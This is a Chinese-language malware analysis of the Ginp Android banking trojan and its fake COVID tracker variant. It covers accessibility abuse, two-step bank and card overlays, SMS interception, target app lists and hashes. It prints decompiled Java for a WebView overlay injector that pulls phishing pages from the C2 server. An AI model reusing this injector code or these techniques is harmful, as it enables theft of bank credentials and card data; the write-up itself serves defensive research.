# [事件] Ginp 两步信用卡覆盖与假新冠追踪器Android木马

* **攻击类型**：密码框诱导 / Android 银行木马动态覆盖层与热点诱饵信用卡窃密（无障碍服务滥用、两步式登录与信用卡绑定 WebView 覆盖、假借疫情防控应用诱导付费绑卡、默认短信应用接管与屏幕流截取）
* **活跃时间与地区**：2019 年 6 月初现身，2019 年 6 月至 11 月快速迭代至少 5 个版本，2020 年 2 月底加入截屏流功能并於 2020 年 3 月借 COVID-19 疫情推出 `Coronavirus Finder` 变体 · 主要集中于西班牙及欧洲多国（最初定向打击西班牙 7 家银行共 24 款应用；2020 年 3 月起样本标签由 `flash-es12` 改为 `flash-2`，呈现向西班牙以外地区扩张趋势）
* **涉事软件与样本**：
  * **伪装应用名称**：早期伪装为 `Google Play Verificator`、`Adobe Flash Player`；2020 年疫情期间伪装为新冠病例追踪应用 `Coronavirus Finder`
  * **ThreatFabric 披露代表性样本（包名 / SHA-256）**：
    * `Google Play Verificator`：`sing.guide.false`（`0ee075219a2dfde018f17561467272633821d19420c08cba14322cc3b93bb5d5`）、`park.rather.dance`（`087a3beea46f3d45649b7506073ef51c784036629ca78601a4593759b253d1b7`）
    * `Adobe Flash Player`：`ethics.unknown.during`（`5ac6901b232c629bc246227b783867a0122f62f9e087ceb86d83d991e92dba2f`）、`solution.rail.forward`（`7eb239cc86e80e6e1866e2b3a132b5af94a13d0d24f92068a6d2e66cfe5c2cea`）、`com.pubhny.hekzhgjty`（`14a1b1dce69b742f7e258805594f07e0c5148b6963c12a8429d6e15ace3a503c`）、`sentence.fancy.humble`（`78557094dbabecdc17fb0edb4e3a94bae184e97b1b92801e4f8eb0f0626d6212`）
  * **本地实测 `Coronavirus Finder` 实样**：
    * 包名：`bgmqkf.xpybwomhl.ljpfhtxfxx`，桌面显示名及无障碍服务名均设为 `Coronavirus Finder`（2020 年，Target SDK 29，体积 `1,450,134` 字节，声明 17 项权限）
    * 签名证书：使用公开泄露的 AOSP 测试密钥（`Email Address: android@android.com, Common Name: Android, Organization: Android, Locality: Mountain View`）
    * SHA-256：`cdae640237fa190c62f0b1d89e504dc0d728e771026b241b1a549f9c8b6d57c0`（样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/Ginp-Banker_cdae640237fa190c.apk`）
  * **目标应用清单（共 24 款，含 Google Play 商店及 7 家西班牙银行 23 款金融/支付应用）**：
    * `com.android.vending`（Play Store）
    * CaixaBank 系列：`es.lacaixa.hceicon2`、`es.lacaixa.mobile.android.newwapicon`、`es.caixabank.caixabanksign`、`es.caixabank.mobile.android.tablet`、`com.imaginbank.app`、`es.lacaixa.app.multiestrella`
    * Bankinter 系列：`com.bankinter.launcher`、`com.bankinter.bkwallet`、`com.bankinter.coincwallet`、`com.bankinter.bankintercard`
    * Bankia 系列：`es.cm.android`、`com.bankia.wallet`、`es.cm.android.tablet`
    * BBVA 系列：`com.bbva.bbvacontigo`、`com.bbva.netcash`
    * EVO Banco 系列：`es.evobanco.bancamovil`、`com.redsys.bizum`
    * Kutxabank 系列：`com.kutxabank.android`、`es.redsys.walletmb.app.kutxa.pro`
    * Santander 系列：`es.bancosantander.apps`、`es.banconsantander.app.tablet`、`es.bancosantander.android.confirming`、`com.tm.sanstp`
  * **核心滥用权限与代码谱系**：`AccessibilityService`（`BIND_ACCESSIBILITY_SERVICE`）、默认短信应用接管（`ENABLE_HIDDEN_SMS`）、`DeviceAdmin`（`START_ADMIN`）、电池优化白名单绕过及屏幕截图流；第三版起大量复用泄露的 `Anubis` 银行木马源码

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：热点主题或常用工具伪装与桌面隐身

* **行为序列与强迫交互**：
  1. **多阶段品牌伪装分发**：2019 年 6 月初版以 `Google Play Verificator` 名义作为纯短信窃密器分发；2019 年 8 月起改以 `Adobe Flash Player` 等常用工具外壳诱导用户通过第三方渠道侧载安装；2020 年 3 月在 COVID-19 居家隔离期间，借 `Coronavirus Finder`（新冠感染者追踪器）名义吸引恐慌情绪中的用户安装。
  2. **冷启动隐藏图标并解密二阶段载荷**：木马在设备上首次启动后，立即将自身应用图标从桌面应用抽屉（app drawer）中移除以隐藏行迹；在 `Coronavirus Finder` 本地实样中，一期 `Application.attachBaseContext` 还会在运行期动态解密内嵌加密资产 `assets/db_dex.nmp`，释放包含无障碍引导与支付窃密逻辑的二阶段 DEX。
* **真实诱骗原话 / 界面文案**：

> **【本地 `Coronavirus Finder` 实样无障碍说明文案摘录】**
> * `"Coronavirus Finder requires accessibility access in order to automatically detect and display locations of inf..."`（宣称需要无障碍访问权限以自动检测并显示感染者所在位置；且无障碍服务 `android:label` 直接复用 `@string/app_name`，与桌面名完全一致）

#### 阶段 2：诱导开启无障碍权限并静默接管系统高危能力

* **行为序列与强迫交互**：
  1. **强迫跳转诱导授予无障碍权限**：首次启动隐藏图标后，木马随即弹出系统无障碍服务开启页面，诱导受害者为伪装应用（如 `Adobe Flash Player` 或 `Coronavirus Finder`）授予“观察操作”和“检索窗口内容”的完全控制权限。
  2. **借无障碍权限自动批复后续高危权限**：一旦用户点击同意开启无障碍服务，Ginp 立即利用自动点击能力在后台为自身授予发短信、拨打电话、绕过电池优化等动态权限，无需受害者再次确认；后续还可通过 C2 指令 `ENABLE_HIDDEN_SMS` 将自身设为默认短信应用、`START_ADMIN` 申请设备管理器权限，并通过 `ENABLE_ACCESSIBILITY` 锁死设置页防止用户关闭无障碍权限。
* **真实诱骗原话 / 界面文案**：

> **【Android 系统无障碍授权弹窗（ThreatFabric 实拍截图）】**
> * `"Use Adobe Flash Player?"` / `"Adobe Flash Player needs to: Observe your actions (Receive notifications when you're interacting with an app.) / Retrieve window content (Inspect the content of a window you're interacting with.)"`（使用 Adobe Flash Player 吗？Adobe Flash Player 需要：观察您的操作 / 检索窗口内容）

![阶段 2 实景（报告原图）：Ginp 伪装为 Adobe Flash Player 诱导受害者点击 OK 开启无障碍服务，以获权观察操作并检索窗口内容](../../assets/report_screenshots/p2_cred/www-threatfabric-com-f377a16b9d_b9dc41b6.png)

#### 阶段 3：两步式网银覆盖层与“假新冠追踪器”信用卡窃密页面

* **行为序列与强迫交互**：
  1. **监听目标应用切前台触发动态 WebView 覆盖**：Ginp 通过无障碍服务实时监测当前处于前台的应用包名。当命中目标列表时，立即启动 `ActivityInjection` 加载全屏 WebView，并携带 `package`、`device_id`（`ANDROID_ID`）、`country` 和 `lang` 参数向 C2（`INJ_URL`）动态拉取对应银行或商店的钓鱼 HTML 页面。
  2. **银行应用两步连环套（先账密、后信用卡“验证身份”）**：早期版本使用通用信用卡收集覆盖层覆盖 Google Play、Facebook、WhatsApp、Chrome、Skype、Instagram、Twitter、Snapchat 与 Viber；后续针对西班牙银行的变体将目标锁定为 24 款应用（Google Play 及 7 家银行客户端），且所有银行覆盖层均采用**两步式设计**——第一步先呈现高仿对应银行的登录界面窃取网银账号密码，紧接着弹出第二步页面，以“验证用户身份”为借口要求受害者填写完整信用卡信息（卡号、有效期、CVV）。当覆盖 HTML 加载到包含 `|DONE|` 标识的结束页时，木马将该包名加入忽略列表并退出注入窗口，避免重复弹窗引起警觉。
  3. **假新冠追踪器（`Coronavirus Finder`）诱导付费采集**：在 2020 年 3 月的变体中，Ginp 接收特殊 C2 指令后直接打开名为 `Coronavirus Finder` 的网页，界面谎称显示用户附近感染新冠病毒的人数，并敦促受害者支付一笔小额费用以查看感染者具体位置；随后引导进入绑卡支付页面套取信用卡数据。本地实样资源包内同时提取到 `gpay_logo` 与 `Verify Payment Method` 伪造 Google Pay 信用卡核验素材。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术（两步式网银覆盖与假新冠追踪器场景）】**
> * 银行覆盖层第二步界面以“验证用户身份（to 'validate' the user identity）”为由，要求用户在输入网银登录凭据后继续提交信用卡详细信息。
> * `Coronavirus Finder` 网页向用户展示所谓的周边新冠感染人数，并诱导用户支付一笔小额费用（a small sum）以解锁查看感染者具体位置，继而提供银行卡填写表单。
> * 本地实样资源中提取的仿冒支付引导按钮文案：`"Verify Payment Method"`（配合 `gpay_logo` 图标冒充 Google Pay 付款验证）。

#### 阶段 4：窃取卡密、拦截转发短信与截屏流盗刷收割

* **行为序列与强迫交互**：
  1. **银行卡与账密直接外传（假交易不扣费）**：在 `Coronavirus Finder` 等诱骗页面中，受害者填入信用卡信息提交后，数据直接发送至攻击者服务器，界面随后无任何后续反馈——攻击者甚至不会真的扣除那笔小额“查询费”，更不会提供任何感染者位置信息，而是直接利用拿到的完整卡号、有效期和 CVV 实施盗刷。
  2. **短信收发接管与实时截屏流监控**：利用已获取的短信与无障碍/截屏能力，Ginp 可通过 `ALL_SMS`、`SEND_SMS`、`SEND_BULK_SMS`、转发入站短信及呼叫转移（`CALL_FORWARD`）截获银行二次验证短信与语音通知；2020 年 2 月底引入的 Anubis 同源截屏流功能还允许攻击者实时回传受害者手机屏幕画面，配合通讯录（`GET_CONTACTS`）与已安装应用列表（`GET_APPS`）完成账户接管与资金转移。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体界面话术。

---

### 真实样本静态逆向与代码对抗特征

* **动态 WebView 覆盖注入与两步结束标记（ThreatFabric 逆向提取 Java 代码）**：
  * `ActivityInjection.onCreate()` 读取目标包名与配置中的 `INJ_URL`，拼接设备 ID、国家与语言参数后在全屏启用 JS 的 `WebView` 中加载远端高仿钓鱼页面：
    ```java
    protected void onCreate(Bundle arg6) {
        super.onCreate(arg6);
        this.packageName = this.getIntent().getStringExtra("packageName");
        this.mContext = this;
        String v6 = this.store.get(this, "INJ_URL");
        Utils v0 = this.Tools;
        v0.Log(this, "[Injector] Starting injection on " + this.packageName, Boolean.valueOf(true));
        WebView v0_1 = new WebView(this);
        v0_1.getSettings().setJavaScriptEnabled(true);
        v0_1.setScrollBarStyle(0);
        v0_1.setWebViewClient(new MyWebViewClient(this, null));
        v0_1.setWebChromeClient(new MyWebChromeClient(this, null));
        String v1_1 = Resources.getSystem().getConfiguration().locale.getCountry();
        String v2 = Resources.getSystem().getConfiguration().locale.getLanguage();
        v0_1.loadUrl(v6 + "?package=" + this.packageName + "&device_id=" + this.store.get(this, "ANDROID_ID") + "&country=" + v1_1.toLowerCase() + "&lang=" + v2.toLowerCase());
        this.setContentView(v0_1);
    }
    ```
  * `onPageFinished()` 检测到 URL 包含 `"|DONE|"` 标记时，确认两步凭据与信用卡收集已完成，立即将该目标包名加入忽略名单并关闭覆盖窗：
    ```java
    public void onPageFinished(WebView arg3, String arg4) {
        if(arg4.contains("|DONE|")) {
            Utils v3 = ActivityInjection.this.Tools;
            Context v4 = ActivityInjection.this.mContext;
            v3.Log(v4, "[Injector] Grabbing on " + ActivityInjection.this.packageName + " completed.", Boolean.valueOf(true));
            ActivityInjection.this.Tools.addPackageToIgnore(ActivityInjection.this.mContext, ActivityInjection.this.packageName);
            ActivityInjection.this.finish();
        }
    }
    ```
* **复用 `Anubis` 源码特征与配置键名**：
  * 后期版本直接引入 2019 年泄露的 `Anubis` 银行木马组件命名与 `SharedPreferences` 配置键名，包括：`isAccessibility`、`time_work`、`time_start_permission`、`url_inj`，并支持 `WRITE_INJECTS`、`READ_INJECTS`、`INJECT_PACKAGE`、`ENABLE_CC_GRABBER`、`ENABLE_EXTENDED_INJECT`、`ENABLE_ACCESSIBILITY`、`ENABLE_HIDDEN_SMS` 等远控指令。
* **本地 `Coronavirus Finder` 实样（`cdae640237fa...`）静态对抗特征**：
  * **双层载荷隐藏**：在 `Application.attachBaseContext` 阶段解密 `assets/db_dex.nmp` 并动态装载二阶段 DEX，使无障碍引导弹窗与高仿支付页逻辑脱离一期 DEX 静态扫描视野。
  * **证书与身份伪装**：使用泄露的 AOSP 测试证书（`android@android.com`）签名；无障碍服务的 `android:label` 直接绑定 `@string/app_name`（`Coronavirus Finder`），在系统无障碍服务列表中与桌面应用同名隐藏；安装包内却包含 `gpay_logo` 与 `Verify Payment Method` 支付窃密素材，呈现明显的“疫情追踪外壳 vs Google Pay 绑卡资源”语义背离。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Ginp: A Malware Patchwork Borrowing From Anubis - ThreatFabric](https://www.threatfabric.com/blogs/ginp_a_malware_patchwork_borrowing_from_anubis)
  * [Ginp Trojan Coronavirus Finder - Kaspersky](https://www.kaspersky.com/blog/ginp-trojan-coronavirus-finder/34338)
* **真实下载样本**：
  * 关联本地实样（`bgmqkf.xpybwomhl.ljpfhtxfxx`，SHA-256 `cdae640237fa190c62f0b1d89e504dc0d728e771026b241b1a549f9c8b6d57c0`）：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Android/malicious_samples/payloads/Ginp-Banker_cdae640237fa190c.apk`
